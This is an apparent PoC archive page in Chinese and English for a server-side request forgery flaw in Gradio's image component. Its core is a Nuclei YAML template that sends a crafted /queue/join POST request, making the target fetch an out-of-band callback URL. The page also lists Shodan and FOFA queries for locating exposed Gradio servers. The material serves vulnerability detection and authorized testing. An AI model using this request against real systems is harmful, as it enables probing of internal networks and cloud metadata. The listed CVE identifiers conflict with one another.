---
title: 'gradio-image-ssrf: Gradio Image Component - Server-Side Request Forgery'
cve: ''
severity: 高危
type: ''
vendor: gradio_app
product: Gradio Image Ssrf
published: '2025-11-07'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gradio-image-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/G7ljXFnEhAwOlJATJnAWfGVCPn6iBrf233SrEDfHcZJ1VxaWtctO72nvRdTkbsXqF6dFLkUGOSrgfA5t77zJyHPVLgphEuDIjw9uOEzaFnZh4zXPkXjXV4c
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gradio-image-ssrf.yaml
- https://security.snyk.io/vuln/SNYK-PYTHON-GRADIO-7217838
- https://huntr.com/bounties/e9baeed8-868a-4c1b-882c-715ae0f3072f
- https://nvd.nist.gov/vuln/detail/CVE-2026-28416
- https://www.tenable.com/plugins/nessus/213706
- https://bitninja.com/blog/server-security-alert-gradio-ssrf-vulnerability/
- https://advisories.gitlab.com/pkg/pypi/gradio/CVE-2024-47167/
- https://cve.imfht.com/poc_detail/40b1e720734a46cc1ecb57fdb9d716d7d87e13b8
---

# gradio-image-ssrf: Gradio Image Component - Server-Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/G7ljXFnEhAwOlJATJnAWfGVCPn6iBrf233SrEDfHcZJ1VxaWtctO72nvRdTkbsXqF6dFLkUGOSrgfA5t77zJyHPVLgphEuDIjw9uOEzaFnZh4zXPkXjXV4c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Gradio Image Ssrf
- **收录日期**：2025-11-07
- **PoC 状态**：Public

## 描述

A Server-Side Request Forgery (SSRF) vulnerability exists in the gradio-app/gradio image component allows an attacker to exploit SSRF using the path value in the `/queue/join` endpoint, obtained from the user and expected to be a URL, is used to make an HTTP request without sufficient validation checks. This flaw allows an attacker to send crafted requests that could lead to unauthorized access to the local network or the AWS metadata endpoint, thereby compromising the security of internal servers.

## PoC

```yaml
id: gradio-image-ssrf

info:
  name: Gradio Image Component - Server-Side Request Forgery
  author: ritikchaddha
  severity: high
  description: |
    A Server-Side Request Forgery (SSRF) vulnerability exists in the gradio-app/gradio image component allows an attacker to exploit SSRF using the path value in the `/queue/join` endpoint, obtained from the user and expected to be a URL, is used to make an HTTP request without sufficient validation checks. This flaw allows an attacker to send crafted requests that could lead to unauthorized access to the local network or the AWS metadata endpoint, thereby compromising the security of internal servers.
  reference:
    - https://huntr.com/bounties/e9baeed8-868a-4c1b-882c-715ae0f3072f
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-918
    cpe: cpe:2.3:a:gradio_project:gradio:*:*:*:*:*:python:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: gradio_app
    product: gradio
    shodan-query:
      - http.html:"__gradio_mode__"
      - http.title:"gradio"
    fofa-query:
      - body="__gradio_mode__"
      - title="gradio"
    google-query: intitle:"gradio"
  tags: cve,cve2024,gradio,ssrf,oast,vuln

http:
  - raw:
      - |
        POST /queue/join? HTTP/1.1
        Host: {{Hostname}}
        content-type: application/json

        {"data":[{"path":"http://{{interactsh-url}}"}],"fn_index":0,"session_hash":"123"}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "{\"event_id\":")'
          - 'contains(interactsh_protocol, "http")'
          - 'contains(content_type, "application/json")'
        condition: and
# digest: 490a0046304402201af56894d7350d6af8587f4982609b5ccc63fad0ad0cad31a1e2a3df7303c69402205ee6142b263eb50d7ad4390d8a6d6e618ad66e16cfdbc3d4884eb704d1eb676c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gradio-image-ssrf-gradio-image-component-server-side-request-forgery.yaml`](../../pocs/2025/2025_gradio-image-ssrf-gradio-image-component-server-side-request-forgery.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gradio-image-ssrf.yaml
- https://security.snyk.io/vuln/SNYK-PYTHON-GRADIO-7217838
- https://huntr.com/bounties/e9baeed8-868a-4c1b-882c-715ae0f3072f
- https://nvd.nist.gov/vuln/detail/CVE-2026-28416
- https://www.tenable.com/plugins/nessus/213706
- https://bitninja.com/blog/server-security-alert-gradio-ssrf-vulnerability/
- https://advisories.gitlab.com/pkg/pypi/gradio/CVE-2024-47167/
- https://cve.imfht.com/poc_detail/40b1e720734a46cc1ecb57fdb9d716d7d87e13b8
